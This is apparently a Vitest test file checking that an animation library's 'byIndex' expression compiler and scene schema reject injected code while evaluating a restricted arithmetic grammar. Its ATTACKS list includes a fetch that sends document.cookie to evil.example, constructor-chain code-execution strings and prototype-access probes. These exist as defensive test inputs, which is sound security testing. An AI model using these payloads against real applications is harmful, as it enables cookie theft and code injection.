import { afterEach, describe, expect, it, vi } from 'vitest';

import { SceneShape } from '$lib';
import type { TweenVars } from '$lib/schemas/scene/index.ts';
import { AnimationBuilder } from '$lib/animations/animationBuilder.ts';
import {
	byIndexExpressionError,
	compileByIndexExpression,
	MAX_BY_INDEX_EXPRESSION_LENGTH
} from '$lib/animations/byIndexExpression.ts';

function builder(data: Record<string, unknown> = {}): any {
	const context = {
		preset: { preset: {} },
		getAllData: () => data,
		getData: (key: string) => data[key]
	};
	const engine = { createTimeline: () => ({}) };
	return new AnimationBuilder(context as any, engine as any);
}

function opacityFor(
	expression: string,
	data: Record<string, unknown> = {},
	fallbackValue?: unknown
) {
	const vars = builder(data).resolveTweenVars({
		opacity: { type: 'byIndex', expression, fallbackValue }
	});
	return vars.opacity as (index: number) => unknown;
}

function sceneWith(expression: string) {
	return {
		id: 's',
		settings: { width: 100, height: 100, duration: 2, fps: 30 },
		assets: [],
		layers: [
			{
				id: 'l',
				components: [
					{
						id: 't',
						type: 'TEXT',
						text: 'hi',
						timeline: { startAt: 0, endAt: 2 },
						appearance: {
							x: 0,
							y: 0,
							width: 100,
							height: 100,
							text: {
								fontFamily: 'Arial',
								fontSize: { value: 20, unit: 'px' },
								color: '#fff',
								textAlign: 'center'
							}
						},
						animations: {
							list: [
								{
									id: 'a',
									name: 'a',
									startAt: 0,
									animation: {
										id: 'p',
										timeline: [
											{
												tweens: [
													{
														method: 'to',
														vars: { opacity: { type: 'byIndex', expression }, duration: 1 }
													}
												]
											}
										]
									}
								}
							]
						}
					}
				]
			}
		]
	};
}

// Code a foreign scene could carry in a byIndex expression.
const ATTACKS = [
	"(globalThis.__byIndexPwned = 'ran', 1)",
	"fetch('https://evil.example/?c=' + document.cookie)",
	"index.constructor.constructor('globalThis.__byIndexPwned = 1')()",
	"data.constructor.constructor('globalThis.__byIndexPwned = 1')()",
	'data.__proto__',
	'this',
	'window',
	'(() => 1)()'
];

describe('byIndex expressions from scene JSON', () => {
	afterEach(() => {
		delete (globalThis as any).__byIndexPwned;
		vi.restoreAllMocks();
	});

	it.each(ATTACKS)('never runs code: %s', (expression) => {
		vi.spyOn(console, 'warn').mockImplementation(() => {});
		const fetchSpy = vi.fn();
		vi.stubGlobal('fetch', fetchSpy);
		try {
			const value = opacityFor(expression, {}, 0.5);
			const results = [0, 1, 2].map((i) => value(i));
			expect((globalThis as any).__byIndexPwned).toBeUndefined();
			expect(fetchSpy).not.toHaveBeenCalled();
			expect(results).toEqual([0.5, 0.5, 0.5]);
		} finally {
			vi.unstubAllGlobals();
		}
	});

	it.each(ATTACKS)('the scene schema rejects: %s', (expression) => {
		expect(SceneShape.safeParse(sceneWith(expression)).success).toBe(false);
	});

	// Every byIndex form documented in the repo (schema docs), plus the shapes those
	// examples combine: index and data reads, arithmetic, comparisons, logic, ternaries.
	it.each([
		['index % 2 === 0 ? 100 : 50', {}, [100, 50, 100, 50]],
		['data.baseValue + index * 10', { baseValue: 5 }, [5, 15, 25, 35]],
		['index * 0.1', {}, [0, 0.1, 0.2, 0.30000000000000004]],
		['-index * 20 + 100', {}, [100, 80, 60, 40]],
		['(index + 1) / 4', {}, [0.25, 0.5, 0.75, 1]],
		['index < 2 && data.on ? 1 : 0', { on: true }, [1, 1, 0, 0]],
		['index > 2 || !data.on ? "end" : "start"', { on: true }, ['start', 'start', 'start', 'end']],
		[
			'index !== 1 ? data.colors[index % 2] : data.style.accent',
			{ colors: ['#f00', '#0f0'], style: { accent: '#00f' } },
			['#f00', '#00f', '#f00', '#0f0']
		],
		['data["base value"] - index', { 'base value': 3 }, [3, 2, 1, 0]],
		['Math.max(0, 1 - index * 0.5)', {}, [1, 0.5, 0, 0]],
		['Math.round(Math.sin(index) * 100)', {}, [0, 84, 91, 14]],
		['index >= 1 ? Math.PI : 0', {}, [0, Math.PI, Math.PI, Math.PI]]
	])('evaluates %s like JavaScript', (expression, data, expected) => {
		const value = opacityFor(expression, data);
		expect([0, 1, 2, 3].map((i) => value(i))).toEqual(expected);
		expect(SceneShape.safeParse(sceneWith(expression)).success).toBe(true);
	});

	it('uses the fallback when a data path is missing', () => {
		const value = opacityFor('data.missing.deep + index', {}, 7);
		vi.spyOn(console, 'warn').mockImplementation(() => {});
		expect(value(0)).toBe(7);
	});
});

describe('compileByIndexExpression', () => {
	const run = (expression: string, index = 0, data: unknown = {}) =>
		compileByIndexExpression(expression)(index, data);

	it.each([
		['1 + 2 * 3 - 4 / 2', 5],
		['(1 + 2) * 3 % 4', 1],
		['2 ** 3', null],
		['1e3 + .5 + 2.', 1002.5],
		['"a" + \'b\' + "\\n\\t\\"\\\'"', 'ab\n\t"\''],
		['1 < 2 && 2 <= 2 && 3 > 2 && 3 >= 3', true],
		['1 == "1" && 1 != 2 && !(1 === "1") && 1 !== 2', true],
		['null || false || 0', 0],
		['true ? false ? 1 : 2 : 3', 2],
		['- - +"4"', 4],
		['Math.min(3, Math.abs(-2), Math.floor(2.7)) + Math.E * 0', 2],
		['Math.atan2(0, 1) + Math.pow(2, 2) + Math.sqrt(9)', 7]
	])('%s', (expression, expected) => {
		if (expected === null) {
			expect(byIndexExpressionError(expression)).toMatch(/Unexpected/);
			return;
		}
		expect(run(expression)).toEqual(expected);
	});

	it('reads only own data properties', () => {
		const data = { list: [10, 20], nested: { a: { b: 'deep' } } };
		expect(run('data.list[index]', 1, data)).toBe(20);
		expect(run('data.list.length', 0, data)).toBe(2);
		expect(run('data.nested["a"].b', 0, data)).toBe('deep');
		expect(run('data.missing', 0, data)).toBeUndefined();
		expect(run('data.list["constructor"]', 0, data)).toBeUndefined();
		expect(run('data["__pro" + "to__"]', 0, data)).toBeUndefined();
		expect(run('data.toString', 0, data)).toBeUndefined();
	});

	it('throws when reading through a value that is not an object', () => {
		expect(() => run('data.missing.deep')).toThrow(/Cannot read "deep" of undefined/);
		expect(() => run('data.list[0].x', 0, { list: [1] })).toThrow(/Cannot read "x" of 1/);
	});

	it.each([
		['', /Unexpected end/],
		['index +', /Unexpected end/],
		['index index', /Unexpected "index"/],
		['(1', /Unexpected end/],
		['1 ? 2', /Unexpected end/],
		['index = 1', /Unexpected character/],
		['index;', /Unexpected character/],
		['`x`', /Unexpected character/],
		['"\\x41"', /Unsupported escape/],
		['010 + index', /Unexpected character/],
		['00', /Unexpected character/],
		['++index', /Unexpected "\+\+"/],
		['--index', /Unexpected "--"/],
		['1--1', /Unexpected "--"/],
		['index++', /Unexpected "\+\+"/],
		['foo', /Unknown name "foo"/],
		['constructor', /Unknown name "constructor"/],
		['toString', /Unknown name "toString"/],
		['Math.toString', /Math.toString is not allowed/],
		['Math.random()', /Math.random is not allowed/],
		['Math.constructor', /Math.constructor is not allowed/],
		['Math', /Unexpected end/],
		['Math.max', /Unexpected end/],
		['Math.max(1,', /Unexpected end/],
		['Math.max(1 2)', /Unexpected "2"/],
		['data.constructor', /"constructor" is not allowed/],
		['data.prototype', /"prototype" is not allowed/],
		['data.', /Unexpected end/],
		['data.1', /Unexpected "\.1"/],
		['data[1', /Unexpected end/],
		['index.x', /Unexpected "\."/],
		['(data).x', /Unexpected "\."/],
		[')', /Unexpected "\)"/]
	])('rejects %s', (expression, message) => {
		expect(byIndexExpressionError(expression)).toMatch(message);
	});

	it('keeps zero, decimals below one and spaced signs', () => {
		expect(run('0 + 0.5 + 0e1 + - -index', 2)).toBe(2.5);
	});

	it('allows an empty Math argument list and trailing whitespace', () => {
		expect(run('Math.max()  ')).toBe(-Infinity);
	});

	it('limits length and nesting', () => {
		expect(byIndexExpressionError('1'.repeat(MAX_BY_INDEX_EXPRESSION_LENGTH))).toBeNull();
		expect(byIndexExpressionError('1'.repeat(MAX_BY_INDEX_EXPRESSION_LENGTH + 1))).toMatch(
			/longer than/
		);
		expect(byIndexExpressionError('('.repeat(60) + '1' + ')'.repeat(60))).toMatch(/too deeply/);
		expect(byIndexExpressionError('- '.repeat(60) + '1')).toMatch(/too deeply/);
		expect(byIndexExpressionError('('.repeat(30) + '1' + ')'.repeat(30))).toBeNull();
	});

	it('rejects a value that is not a string', () => {
		expect(byIndexExpressionError(42 as unknown as string)).toMatch(/must be a string/);
	});
});

describe('byIndex values in the animation schema', () => {
	it('checks byIndex values in vars.from and requires an expression', () => {
		const scene: any = sceneWith('index');
		const tween = scene.layers[0].components[0].animations.list[0].animation.timeline[0].tweens[0];
		tween.method = 'fromTo';
		tween.vars.from = { opacity: { type: 'byIndex', expression: 'alert(1)' } };
		expect(SceneShape.safeParse(scene).success).toBe(false);
		tween.vars.from = { opacity: { type: 'byIndex', expression: 'index / 2' } };
		expect(SceneShape.safeParse(scene).success).toBe(true);
		tween.vars.x = { type: 'byIndex' };
		expect(SceneShape.safeParse(scene).success).toBe(false);
	});

	it('does not read a byIndex value as a fromData lookup', () => {
		const scene: any = sceneWith('index');
		const tween = scene.layers[0].components[0].animations.list[0].animation.timeline[0].tweens[0];
		tween.vars.duration = { type: 'byIndex', fromData: 'durations' };
		expect(SceneShape.safeParse(scene).success).toBe(false);
		tween.vars.duration = { fromData: 'durations' };
		expect(SceneShape.safeParse(scene).success).toBe(true);
		tween.vars.duration = { type: 'fromData', fromData: 'durations' };
		expect(SceneShape.safeParse(scene).success).toBe(true);
	});

	it('keeps byIndex narrowing on the public TweenVars type', () => {
		const expressionOf = (duration: TweenVars['duration']) =>
			typeof duration === 'object' &&
			duration !== null &&
			'type' in duration &&
			duration.type === 'byIndex'
				? duration.expression
				: null;
		expect(expressionOf({ type: 'byIndex', expression: 'index' })).toBe('index');
		expect(expressionOf({ fromData: 'durations', mode: 'cycle' })).toBeNull();
	});

	it('accepts other primitive tween vars but no nested vars objects', () => {
		const scene: any = sceneWith('index');
		const tween = scene.layers[0].components[0].animations.list[0].animation.timeline[0].tweens[0];
		tween.vars.repeat = 2;
		expect(SceneShape.safeParse(scene).success).toBe(true);
		tween.vars.motionPath = { path: [{ x: 0 }], type: 'soft' };
		expect(SceneShape.safeParse(scene).success).toBe(false);
	});
});
